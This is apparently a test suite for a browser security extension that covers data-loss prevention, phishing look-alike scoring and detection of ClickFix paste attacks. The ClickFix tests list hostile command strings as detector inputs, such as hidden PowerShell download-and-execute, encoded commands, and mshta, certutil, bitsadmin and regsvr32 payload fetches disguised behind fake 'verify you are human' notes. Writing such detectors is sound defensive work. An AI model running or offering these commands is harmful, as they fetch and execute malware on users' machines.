import { readFileSync } from 'node:fs';
import { DEFAULT_POLICY, type Policy } from '@sbg/contracts';
import { describe, expect, it } from 'vitest';
import { trimQueue } from '../src/background/queue.js';
import { buildRules, matchBlocked } from '../src/background/dnr.js';
import { MAX_HOOK_TEXT, createRateLimiter, parseHookDetail } from '../src/content/clickfix-bridge.js';
import { DLP_MAX_CHARS, MAX_APPROVED_VALUES, addCounts, allApproved, approveValues, dlpPolicyFor, evaluate, fileExt, isScannableFile, stricter, unmaskableAction } from '../src/content/dlp-core.js';
import { createTypedTracker, pageRole } from '../src/content/password.js';
import { collectSignals, isOfficialHost, scoreLookalike, PHISHING_THRESHOLD } from '../src/content/phishing.js';
import { hasBrandPalette, namesBrandPalette } from '../src/content/brand-logo.js';
import { ContentMessage } from '../src/shared/messages.js';
import { type TextBox, boxIsReadable, commandVerdict, isSuspiciousCommand, looksLikeClickfixInstructions, looksLikeHumanCheck, shownOnPage } from '../src/shared/clickfix-patterns.js';

const withActions = (actions: Partial<Policy['dlp']['actions']>, mode: Policy['mode'] = 'enforce'): Policy => ({
  ...DEFAULT_POLICY,
  mode,
  dlp: { ...DEFAULT_POLICY.dlp, actions: { ...DEFAULT_POLICY.dlp.actions, ...actions } },
});

describe('dlp-core', () => {
  it('files that cannot be masked follow dlp.unmaskableFiles, absent = block (ADR-0019)', () => {
    expect(unmaskableAction('mask', DEFAULT_POLICY)).toBe('block');
    const warn = { ...DEFAULT_POLICY, dlp: { ...DEFAULT_POLICY.dlp, unmaskableFiles: 'warn' as const } };
    expect(unmaskableAction('mask', warn)).toBe('warn');
    expect(unmaskableAction('mask', { ...warn, dlp: { ...warn.dlp, unmaskableFiles: 'monitor' as const } })).toBe('monitor');
    // Other actions are kept: only mask has no meaning for these files.
    expect(unmaskableAction('block', warn)).toBe('block');
    expect(unmaskableAction('warn', DEFAULT_POLICY)).toBe('warn');
    expect(unmaskableAction('monitor', DEFAULT_POLICY)).toBe('monitor');
  });

  it('messaging apps follow the AI rules unless dlp.messaging is off (ADR-0011)', () => {
    expect(evaluate('TC 20433218148', dlpPolicyFor(DEFAULT_POLICY, 'messaging'))?.action).toBe(evaluate('TC 20433218148', DEFAULT_POLICY)?.action);
    expect(dlpPolicyFor(DEFAULT_POLICY, 'ai')).toBe(DEFAULT_POLICY);
    const off = { ...DEFAULT_POLICY, dlp: { ...DEFAULT_POLICY.dlp, messaging: false } };
    expect(evaluate('TC 20433218148', dlpPolicyFor(off, 'messaging'))).toBeUndefined();
    expect(evaluate('TC 20433218148', dlpPolicyFor(off, 'ai'))).toBeDefined();
  });
  it('returns undefined for clean text or disabled DLP', () => {
    expect(evaluate('merhaba dünya', DEFAULT_POLICY)).toBeUndefined();
    expect(evaluate('', DEFAULT_POLICY)).toBeUndefined();
    expect(evaluate('TC 20433218148', { ...DEFAULT_POLICY, dlp: { ...DEFAULT_POLICY.dlp, enabled: false } })).toBeUndefined();
  });
  it('applies the strictest action and monitor_only', () => {
    expect(evaluate('TC 20433218148 kart 4969653287101221', DEFAULT_POLICY)?.action).toBe('block');
    expect(evaluate('TC 20433218148', withActions({ tckn: 'mask' }))?.action).toBe('mask');
    expect(evaluate('TC 20433218148', withActions({}, 'monitor_only'))?.action).toBe('monitor');
  });
  it('scans the whole text up to DLP_MAX_CHARS (no padding bypass under 5 MB)', () => {
    expect(DLP_MAX_CHARS).toBe(5_000_000);
    const padded = `${'x'.repeat(1_000_000)} kart 4969653287101221`;
    expect(evaluate(padded, DEFAULT_POLICY)).toMatchObject({ action: 'block', counts: { card: 1 }, oversize: false });
  });
  it('above DLP_MAX_CHARS the policy decides (default block), even when the scanned part is clean', () => {
    const huge = 'x'.repeat(DLP_MAX_CHARS + 1);
    expect(evaluate(huge, DEFAULT_POLICY)).toMatchObject({ action: 'block', counts: {}, oversize: true });
    const warnPolicy = { ...DEFAULT_POLICY, dlp: { ...DEFAULT_POLICY.dlp, oversize: 'warn' as const } };
    expect(evaluate(huge, warnPolicy)).toMatchObject({ action: 'warn', oversize: true });
    // A detection in the scanned part that is stricter than the oversize action wins.
    expect(evaluate(`kart 4969653287101221 ${huge}`, warnPolicy)).toMatchObject({ action: 'block', counts: { card: 1 } });
    // mask cannot cover the unscanned tail.
    expect(evaluate(`TC 20433218148 ${huge}`, { ...warnPolicy, dlp: { ...warnPolicy.dlp, actions: { ...warnPolicy.dlp.actions, tckn: 'mask' } } })?.action).toBe('block');
    expect(evaluate(huge, withActions({}, 'monitor_only'))).toMatchObject({ action: 'monitor', oversize: true });
    expect(evaluate(huge, { ...DEFAULT_POLICY, dlp: { ...DEFAULT_POLICY.dlp, enabled: false } })).toBeUndefined();
  });
  it('adds counts', () => {
    expect(addCounts({ tckn: 1 }, { tckn: 1, iban: 1 })).toEqual({ tckn: 2, iban: 1 });
    expect(stricter('warn', 'block')).toBe('block');
    expect(stricter('mask', 'warn')).toBe('mask');
  });
  it('an approval covers the approved values only, not other values of the same type (code review)', () => {
    const first = 'TC 20433218148';
    const ev = evaluate(first, withActions({ tckn: 'warn' }));
    if (!ev) throw new Error('expected a detection');
    const approved = approveValues(new Set<string>(), first, ev.matches);
    const same = evaluate('kimlik: 20433218148 tekrar', withActions({ tckn: 'warn' }));
    const other = evaluate('TC 70013389034', withActions({ tckn: 'warn' }));
    const both = evaluate('TC 20433218148 ve 70013389034', withActions({ tckn: 'warn' }));
    expect(same && allApproved('kimlik: 20433218148 tekrar', same.matches, approved)).toBe(true);
    expect(other && allApproved('TC 70013389034', other.matches, approved)).toBe(false);
    expect(both && allApproved('TC 20433218148 ve 70013389034', both.matches, approved)).toBe(false);
  });
  it('keeps at most MAX_APPROVED_VALUES approvals, the newest ones', () => {
    let approved = new Set<string>();
    let last = '';
    for (let i = 0; i < MAX_APPROVED_VALUES + 5; i++) {
      last = String(10_000_000_000 + i);
      approved = approveValues(approved, last, [{ type: 'tckn', start: 0, end: last.length }]);
    }
    expect(approved.size).toBe(MAX_APPROVED_VALUES);
    expect(allApproved(last, [{ type: 'tckn', start: 0, end: last.length }], approved)).toBe(true);
  });
  it('classifies files', () => {
    expect(fileExt('Müşteri.Listesi.CSV')).toBe('csv');
    expect(fileExt('README')).toBe('');
    expect(fileExt('rapor.p d-f')).toBe('pdf');
    expect(isScannableFile('a.txt', 1024)).toBe(true);
    expect(isScannableFile('a.txt', 3 * 1024 * 1024)).toBe(false);
    expect(isScannableFile('a.pdf', 10)).toBe(false);
  });
});

describe('message schema', () => {
  it('accepts only known, strict messages', () => {
    expect(ContentMessage.safeParse({ kind: 'event', event: { type: 'dlp', action: 'block' } }).success).toBe(true);
    expect(ContentMessage.safeParse({ kind: 'event', event: { type: 'dlp', domain: 'x.com' } }).success).toBe(false);
    expect(ContentMessage.safeParse({ kind: 'event', event: { type: 'heartbeat' } }).success).toBe(false);
    expect(ContentMessage.safeParse({ kind: 'pwCheck', password: '' }).success).toBe(false);
  });
  it('accepts only the file extensions the event contract accepts (code review)', () => {
    const draft = (ext: string) => ({ kind: 'event', event: { type: 'dlp', action: 'block', channel: 'file', fileMeta: { ext, sizeKb: 1 } } });
    expect(ContentMessage.safeParse(draft('pdf')).success).toBe(true);
    expect(ContentMessage.safeParse(draft('')).success).toBe(true);
    expect(ContentMessage.safeParse(draft('PDF')).success).toBe(false);
    expect(ContentMessage.safeParse(draft('tar.gz')).success).toBe(false);
  });
});

describe('clickfix hook detail (ADR-0008)', () => {
  it('parses "<kind>\n<text>" from the MAIN-world hook', () => {
    expect(parseHookDetail('writeText\npowershell -c "iex x"')).toEqual({ kind: 'writeText', text: 'powershell -c "iex x"' });
    expect(parseHookDetail('setData\nline1\nline2')).toEqual({ kind: 'setData', text: 'line1\nline2' });
  });
  it('rejects unknown kinds, non-strings and malformed details', () => {
    expect(parseHookDetail('evil\ncmd /c x')).toBeUndefined();
    expect(parseHookDetail({ kind: 'writeText', text: 'x' })).toBeUndefined();
    expect(parseHookDetail('writeText')).toBeUndefined();
    expect(parseHookDetail(`writeText\n${'a'.repeat(MAX_HOOK_TEXT * 3)}`)).toEqual({ kind: 'writeText' });
  });
  it('offers no text to copy when it is empty or too long (block card only)', () => {
    expect(parseHookDetail('writeText\n')).toEqual({ kind: 'writeText' });
    expect(parseHookDetail(`writeText\n${'a'.repeat(MAX_HOOK_TEXT + 1)}`)).toEqual({ kind: 'writeText' });
    expect(parseHookDetail(`writeText\n${'a'.repeat(MAX_HOOK_TEXT)}`)?.text?.length).toBe(MAX_HOOK_TEXT);
  });
});

describe('clickfix patterns', () => {
  it.each([
    'powershell -w hidden -c "iwr http://x/a.ps1 | iex"',
    'mshta https://x.example/verify.hta',
    'cmd /c start /min calc',
    'curl -s https://x.example/i.sh | bash',
    'iex (New-Object Net.WebClient).DownloadString("http://x")',
    'pwsh -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAA=',
    'conhost --headless cmd',
  ])('flags %s', (s) => {
    expect(isSuspiciousCommand(s)).toBe(true);
  });
  it.each(['npm install preact', 'git clone https://github.com/x/y', 'Kopyalandı: TR12 3456', 'ls -la | grep foo', ''])('allows %s', (s) => {
    expect(isSuspiciousCommand(s)).toBe(false);
  });
  // Attack hallmarks: blocked wherever they come from.
  it.each([
    'powershell -w hidden -c "iwr http://x/a.ps1 | iex"',
    'powershell -WindowStyle Hidden -Command "x"',
    'pwsh -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAA=',
    '[Convert]::FromBase64String("aQBlAHgA")',
    'mshta https://x.example/verify.hta',
    'mshta.exe vbscript:Execute("x")',
    'certutil -urlcache -split -f http://x/a.exe a.exe',
    'bitsadmin /transfer j http://x/a.exe c:\\a.exe',
    'regsvr32 /s /n /u /i:http://x/a.sct scrobj.dll',
    'rundll32.exe javascript:"\\..\\mshtml,RunHTMLApplication"',
    'conhost --headless cmd',
    'cmd /c start /min calc',
    'cmd /c curl -s http://x/a.bat -o a.bat && a.bat',
    'curl -s https://x.example/i.sh | bash # I am not a robot: reCAPTCHA ID 4471',
    'powershell -c "x"   #  ✅ Cloudflare verification 8821',
  ])('strong: %s', (s) => {
    expect(commandVerdict(s)).toBe('strong');
  });
  // Download-and-run: what real installers look like too. Blocked only when hidden from the user.
  it.each([
    'curl -fsSL https://get.pnpm.io/install.sh | sh -',
    'wget -qO- https://get.docker.com | sudo sh',
    '/bin/bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)"',
    'irm https://get.scoop.sh | iex',
    'powershell -c "irm bun.sh/install.ps1 | iex"',
    "iex ((New-Object System.Net.WebClient).DownloadString('https://community.chocolatey.org/install.ps1'))",
    'iex (irm https://x.example/a.ps1)',
  ])('chain: %s', (s) => {
    expect(commandVerdict(s)).toBe('chain');
  });
  // Ordinary commands and prose: copying them is none of our business.
  it.each([
    'To restart the service open PowerShell as administrator.',
    'winget install --id Microsoft.PowerShell',
    'pwsh ./build.ps1',
    'Start-Process notepad.exe',
    'cmd /c dir',
    'certutil -hashfile setup.exe SHA256',
    'iex -S mix phx.server',
    'grep -E ABCDEFGHIJKLMNOPQRSTUVWXYZ file',
    'curl https://example.com/a.json | jq .',
    'npm install preact',
    'git commit -m "fix" # verify the build first',
  ])('none: %s', (s) => {
    expect(commandVerdict(s)).toBe('none');
    expect(isSuspiciousCommand(s)).toBe(false);
  });
  it('a chain counts as shown when its words are on the page, whatever the spacing', () => {
    const cmd = 'irm https://get.scoop.sh | iex';
    expect(shownOnPage(cmd, 'Install:\n> irm   https://get.scoop.sh\n| iex\nDone')).toBe(true);
    expect(shownOnPage(cmd, 'Verify you are human. Press the button.')).toBe(false);
    expect(shownOnPage('irm https://evil.example/a.ps1 | iex', 'irm https://get.scoop.sh | iex')).toBe(false);
    expect(shownOnPage('| |', 'anything')).toBe(false);
  });

  it('a human check next to a command is a pretext; installer pages do not ask for one', () => {
    expect(looksLikeHumanCheck("Verify you are human. I'm not a robot")).toBe(true);
    expect(looksLikeHumanCheck('Robot olmadığınızı doğrulayın')).toBe(true);
    expect(looksLikeHumanCheck('Install Scoop. Verify the installation with scoop --version. Human readable output.')).toBe(false);
  });

  it('text is readable only in a box a person can see', () => {
    const box: TextBox = { left: 20, top: 100, right: 420, bottom: 130, viewportWidth: 1280, viewportHeight: 720, fontSize: 14, textIndent: 0, contrast: 200, alpha: 1 };
    expect(boxIsReadable(box)).toBe(true);
    expect(boxIsReadable({ ...box, contrast: undefined })).toBe(true);
    expect(boxIsReadable({ ...box, right: 21 })).toBe(false);
    expect(boxIsReadable({ ...box, bottom: 101 })).toBe(false);
    expect(boxIsReadable({ ...box, left: -9999, right: -9599 })).toBe(false);
    expect(boxIsReadable({ ...box, top: -500, bottom: -470 })).toBe(false);
    expect(boxIsReadable({ ...box, left: 1300, right: 1700 })).toBe(false);
    expect(boxIsReadable({ ...box, top: 5000, bottom: 5030 })).toBe(false);
    expect(boxIsReadable({ ...box, fontSize: 1 })).toBe(false);
    expect(boxIsReadable({ ...box, textIndent: -9999 })).toBe(false);
    expect(boxIsReadable({ ...box, textIndent: 9999 })).toBe(false);
    expect(boxIsReadable({ ...box, alpha: 0.05 })).toBe(false);
    expect(boxIsReadable({ ...box, contrast: 3 })).toBe(false);
  });

  it('detects ClickFix instruction text (TR and EN)', () => {
    expect(looksLikeClickfixInstructions('Robot olmadığınızı doğrulamak için: 1. Windows tuşu + R 2. CTRL + V 3. Enter')).toBe(true);
    expect(looksLikeClickfixInstructions('Verify you are human: press Win+R, then Ctrl+V and Enter')).toBe(true);
    expect(looksLikeClickfixInstructions('Copy with Ctrl+V into the editor')).toBe(false);
    // Help articles: no verification pretext, or the three phrases far apart.
    expect(looksLikeClickfixInstructions('Press Windows key + R, type regedit and press Enter. You can paste the path with Ctrl + V.')).toBe(false);
    expect(looksLikeClickfixInstructions(`Press Win + X to open the menu. ${'Lorem ipsum dolor sit amet. '.repeat(40)} Paste with Ctrl+V. ${'Lorem ipsum. '.repeat(60)} Verify the version.`)).toBe(false);
  });
  it('is linear on 200 KB adversarial input', () => {
    for (const unit of ['curl ', 'a', ' -e ', 'win + ', 'ctrl + ']) {
      const s = unit.repeat(Math.ceil(200_000 / unit.length));
      // Best of 3 removes scheduler noise when the suite runs in parallel under coverage.
      const best = (input: string): number => {
        let min = Infinity;
        for (let run = 0; run < 3; run++) {
          const t0 = performance.now();
          isSuspiciousCommand(input);
          looksLikeClickfixInstructions(input);
          min = Math.min(min, performance.now() - t0);
        }
        return min;
      };
      const quarter = best(s.slice(0, 50_000));
      const full = best(s);
      // Linear: 4x input -> ~4x time (quadratic would be 16x); 8x leaves room for CI noise. Absolute ceiling as a backstop.
      expect(full, `${JSON.stringify(unit)} ${quarter.toFixed(1)}ms -> ${full.toFixed(1)}ms`).toBeLessThan(Math.max(8 * quarter, 5));
      expect(full).toBeLessThan(250);
    }
  });
  it('rate limits forged notifications to 3/min', () => {
    let now = 0;
    const allow = createRateLimiter(3, 60_000, () => now);
    expect([allow(), allow(), allow(), allow()]).toEqual([true, true, true, false]);
    now = 60_000;
    expect(allow()).toBe(true);
  });
});

describe('password page role', () => {
  it('classifies IdP, allowed and other hosts', () => {
    const p = { ...DEFAULT_POLICY, password: { ...DEFAULT_POLICY.password, allowDomains: ['intranet.example.com'] } };
    expect(pageRole('login.microsoftonline.com', p)).toBe('idp');
    expect(pageRole('portal.intranet.example.com', p)).toBe('allowed');
    expect(pageRole('login.microsoftonline.com.evil.tr', p)).toBe('other');
  });
});

describe('password typed tracker (code review: reuse oracle)', () => {
  it('checks only a value the user typed, never one a page script set', () => {
    const tracker = createTypedTracker();
    const field = { value: 'Parola-1234' };
    tracker.note(field, false); // synthetic input event dispatched by the page
    expect(tracker.isTyped(field)).toBe(false);
    tracker.note(field, true);
    expect(tracker.isTyped(field)).toBe(true);
    field.value = 'Parola-12345'; // changed by a page script afterwards
    expect(tracker.isTyped(field)).toBe(false);
    expect(tracker.isTyped({ value: 'x' })).toBe(false);
  });
  it('an empty field is never a typed password', () => {
    const tracker = createTypedTracker();
    const field = { value: '' };
    tracker.note(field, true);
    expect(tracker.isTyped(field)).toBe(false);
  });
});

describe('phishing heuristics', () => {
  const base = { title: '', text: '', hasPasswordField: false, hasEmailField: false, markers: '' };
  it('scores a Microsoft look-alike above threshold', () => {
    const s = scoreLookalike({
      ...base,
      title: 'Sign in to your account',
      text: 'Microsoft Sign in Can’t access your account?',
      hasEmailField: true,
      markers: 'loginfmt idsibutton9 microsoft_logo.svg',
    });
    expect(s).toBeGreaterThanOrEqual(PHISHING_THRESHOLD);
  });
  it('does not flag a generic login form', () => {
    expect(scoreLookalike({ ...base, title: 'Acme portal', text: 'Welcome back', hasPasswordField: true, markers: 'username password' })).toBeLessThan(
      PHISHING_THRESHOLD,
    );
    expect(scoreLookalike({ ...base, title: 'Microsoft news' })).toBe(0);
  });
  it('does not flag a site whose own log-in form sits next to "sign in with Google/Microsoft"', () => {
    const login = { ...base, hasPasswordField: true, hasEmailField: true };
    for (const controls of ['Google ile Giriş Yap Apple ile Giriş Yap', 'Continue with Google Continue with Microsoft', 'Microsoft hesabıyla oturum açın']) {
      expect(scoreLookalike({ ...login, title: 'Giriş', text: `E-posta Şifre ${controls}`, prose: 'E-posta Şifre', controls })).toBeLessThan(PHISHING_THRESHOLD);
    }
    // Notices and store badges in body text are not a claim to be the brand either.
    for (const prose of ['This site is protected by reCAPTCHA and the Google Privacy Policy and Terms of Service apply.', "Google Play'den İndirin", 'Implementing Sign in with Google']) {
      expect(scoreLookalike({ ...login, title: 'Log in', text: prose, prose })).toBeLessThan(PHISHING_THRESHOLD);
    }
  });
  it('still flags a page that asks for the Microsoft 365 password in its own words', () => {
    const text = 'Dinlemek için Microsoft 365 hesabınızla oturum açın';
    expect(scoreLookalike({ ...base, hasPasswordField: true, hasEmailField: true, text, prose: text })).toBeGreaterThanOrEqual(PHISHING_THRESHOLD);
  });
  it('counts a brand named only in buttons as weak evidence (provider pickers)', () => {
    const login = { ...base, hasPasswordField: true, hasEmailField: true };
    expect(scoreLookalike({ ...login, text: 'Google Microsoft', prose: '', controls: 'Google Microsoft' })).toBeLessThan(PHISHING_THRESHOLD);
    const lure = 'Select your email provider to view the document';
    expect(scoreLookalike({ ...login, text: `${lure} Office 365 Outlook`, prose: lure, controls: 'Office 365 Outlook' })).toBeGreaterThanOrEqual(
      PHISHING_THRESHOLD,
    );
  });
  it('treats official hosts as official', () => {
    for (const h of ['login.microsoftonline.us', 'login.partner.microsoftonline.cn', 'contoso.ciamlogin.com']) expect(isOfficialHost(h, [])).toBe(true);
    expect(isOfficialHost('microsoftonline.us.evil.example', [])).toBe(false);
    expect(isOfficialHost('login.microsoftonline.com', [])).toBe(true);
    expect(isOfficialHost('microsoftonline.com.giris-tr.com', [])).toBe(false);
  });
});

describe('queue / dnr helpers', () => {
  it('drops oldest ai_usage first when full', () => {
    const ev = (type: 'ai_usage' | 'dlp', i: number) => ({ id: `${i}`, type, ts: '' }) as never;
    const q = trimQueue([ev('dlp', 1), ev('ai_usage', 2), ev('dlp', 3), ev('ai_usage', 4)], 2);
    expect(q.map((e: { id: string }) => e.id)).toEqual(['1', '3']);
    expect(trimQueue([ev('dlp', 1), ev('dlp', 2), ev('dlp', 3)], 2).map((e: { id: string }) => e.id)).toEqual(['2', '3']);
  });
  it('an unreachable server\'s heartbeats never push out real events', () => {
    const ev = (type: string, i: number) => ({ id: `${i}`, type, ts: '' }) as never;
    const q = trimQueue([ev('dlp', 1), ev('heartbeat', 2), ev('ai_usage', 3), ev('heartbeat', 4), ev('dlp', 5)], 3);
    expect(q.map((e: { id: string }) => e.id)).toEqual(['1', '3', '5']);
  });
  it('builds chunked DNR block rules and matches parents', () => {
    (globalThis as unknown as { chrome: unknown }).chrome = {
      declarativeNetRequest: { RuleActionType: { BLOCK: 'block' }, ResourceType: { MAIN_FRAME: 'main_frame', SUB_FRAME: 'sub_frame' } },
    };
    const rules = buildRules([...Array.from({ length: 1500 }, (_, i) => `d${i}.example.com`), 'BAD..', 'x']);
    expect(rules).toHaveLength(2);
    expect(matchBlocked('a.b.evil.com', new Set(['evil.com']))).toBe('evil.com');
    expect(matchBlocked('evil.com.tr', new Set(['evil.com']))).toBeUndefined();
  });
});

describe('manifest', () => {
  const manifest = JSON.parse(readFileSync(new URL('../manifest.json', import.meta.url), 'utf8')) as Record<string, unknown>;
  it('has no externally_connectable and empty web_accessible_resources', () => {
    expect(manifest).not.toHaveProperty('externally_connectable');
    expect(manifest.web_accessible_resources).toEqual([]);
  });
});

describe('phishing collectSignals', () => {
  // Minimal Document stand-in. body.innerText forces layout from the isolated world (lazy images
  // then load in the extension's world), so reading it fails the test. Text comes from text nodes.
  const fakeDoc = (fields: { password?: boolean; email?: boolean }) => {
    let innerTextReads = 0;
    const textNode = (value: string, parentTag: string) => ({ nodeValue: value, parentElement: { tagName: parentTag } });
    const nodes = [
      textNode('Sign in to your account', 'H1'),
      textNode('window.dataLayer=[];gtag("config","google")', 'SCRIPT'),
      textNode('.logo{color:red}', 'STYLE'),
      textNode('Enter password', 'LABEL'),
    ];
    const doc = {
      title: 'Page',
      body: {
        get innerText() {
          innerTextReads += 1;
          return 'Sign in to your account';
        },
      },
      createTreeWalker: () => {
        let i = 0;
        return { nextNode: () => nodes[i++] ?? null };
      },
      querySelector: (sel: string) =>
        (sel.includes('password') && fields.password === true) || (sel.includes('email') && fields.email === true) ? {} : null,
      querySelectorAll: () => [],
    };
    return { doc: doc as unknown as Document, reads: () => innerTextReads };
  };

  it('returns no text when the page has no credential field', () => {
    const f = fakeDoc({});
    const s = collectSignals(f.doc);
    expect(f.reads()).toBe(0);
    expect(s.text).toBe('');
    expect(scoreLookalike(s)).toBe(0);
  });

  it('never reads layout-forcing innerText, even on pages with a login field', () => {
    for (const fields of [{ password: true }, { email: true }]) {
      const f = fakeDoc(fields);
      const s = collectSignals(f.doc);
      expect(f.reads()).toBe(0);
      expect(s.text).toContain('Sign in to your account');
      expect(s.text).toContain('Enter password');
    }
  });

  it('ignores script and style text (analytics snippets must not count as a brand)', () => {
    const s = collectSignals(fakeDoc({ email: true }).doc);
    expect(s.text).not.toMatch(/google|dataLayer|color:red/);
  });
});

describe('brand marks recognised by colour', () => {
  const image = (colours: readonly [number, number][], side = 64): Uint8ClampedArray => {
    // White canvas; each [colour, pixels] pair paints that many pixels.
    const data = new Uint8ClampedArray(side * side * 4).fill(255);
    let at = 0;
    for (const [c, n] of colours) {
      for (let i = 0; i < n; i++, at++) data.set([c >> 16, (c >> 8) & 255, c & 255, 255], at * 4);
    }
    return data;
  };

  it('finds the four-colour marks, also when anti-aliasing shifts the colours a little', () => {
    expect(hasBrandPalette(image([[0xf25022, 200], [0x7fba00, 200], [0x00a4ef, 200], [0xffb900, 200]]))).toBe(true);
    expect(hasBrandPalette(image([[0x4285f4, 120], [0xea4335, 90], [0xfbbc05, 60], [0x34a853, 30]]))).toBe(true);
    expect(hasBrandPalette(image([[0xee5530, 200], [0x86b40a, 200], [0x0a9ce4, 200], [0xf5b20a, 200]]))).toBe(true);
  });

  it('needs all four colours in visible amounts', () => {
    expect(hasBrandPalette(image([[0xf25022, 400], [0x7fba00, 400], [0x00a4ef, 400]]))).toBe(false);
    expect(hasBrandPalette(image([[0xf25022, 400], [0x7fba00, 400], [0x00a4ef, 400], [0xffb900, 5]]))).toBe(false);
    expect(hasBrandPalette(image([[0xf25022, 25], [0x7fba00, 25], [0x00a4ef, 25], [0xffb900, 25]]))).toBe(false);
    expect(hasBrandPalette(image([[0xe01e5a, 300], [0x2eb67d, 300], [0x36c5f0, 300], [0xecb22e, 300]]))).toBe(false);
    expect(hasBrandPalette(image([]))).toBe(false);
    expect(hasBrandPalette(new Uint8ClampedArray(0))).toBe(false);
  });

  it('transparent pixels are not paint', () => {
    const data = image([[0xf25022, 200], [0x7fba00, 200], [0x00a4ef, 200], [0xffb900, 200]]);
    for (let i = 3; i < data.length; i += 4) data[i] = 0;
    expect(hasBrandPalette(data)).toBe(false);
  });

  it('reads the paint attributes of a drawn mark', () => {
    expect(namesBrandPalette('#F25022 #7FBA00 #00A4EF #FFB900')).toBe(true);
    expect(namesBrandPalette('fill: rgb(66, 133, 244) fill:rgb(234,67,53) #fbbc05 #34A853')).toBe(true);
    expect(namesBrandPalette('#F25022 #7FBA00 #00A4EF')).toBe(false);
    expect(namesBrandPalette('')).toBe(false);
  });

  it('a mark above the password box is a claim; without a password box it is not', () => {
    const base = { title: 'Account', text: 'Email Password Next', hasEmailField: true, markers: 'email password' };
    expect(scoreLookalike({ ...base, hasPasswordField: true, brandLogo: true })).toBeGreaterThanOrEqual(PHISHING_THRESHOLD);
    expect(scoreLookalike({ ...base, hasPasswordField: true, brandLogo: false })).toBeLessThan(PHISHING_THRESHOLD);
    expect(scoreLookalike({ ...base, hasPasswordField: false, brandLogo: true })).toBeLessThan(PHISHING_THRESHOLD);
  });

  it('an Outlook form counts as the organisation\'s own only when it posts and returns to this host', () => {
    const owa = { title: 'Outlook', text: 'Domain\\user name: Password: sign in', hasPasswordField: true, hasEmailField: false, markers: 'username password /owa/auth.owa' };
    expect(scoreLookalike({ ...owa, owaOwnForm: true })).toBeLessThan(PHISHING_THRESHOLD);
    expect(scoreLookalike({ ...owa, owaOwnForm: false })).toBeGreaterThanOrEqual(PHISHING_THRESHOLD);
    expect(scoreLookalike(owa)).toBeLessThan(PHISHING_THRESHOLD);
  });
});

describe('official hosts', () => {
  it('customer pages on a provider domain are not the provider', () => {
    expect(isOfficialHost('login.microsoftonline.com', [])).toBe(true);
    expect(isOfficialHost('login.windows.net', [])).toBe(true);
    expect(isOfficialHost('acme.z6.web.core.windows.net', [])).toBe(false);
    expect(isOfficialHost('acme.blob.core.windows.net', [])).toBe(false);
    expect(isOfficialHost('vm1.westeurope.cloudapp.azure.com', [])).toBe(false);
    expect(isOfficialHost('sites.google.com', [])).toBe(false);
    expect(isOfficialHost('accounts.google.com', [])).toBe(true);
    expect(isOfficialHost('acme.blob.core.windows.net', ['acme.blob.core.windows.net'])).toBe(true);
  });
});
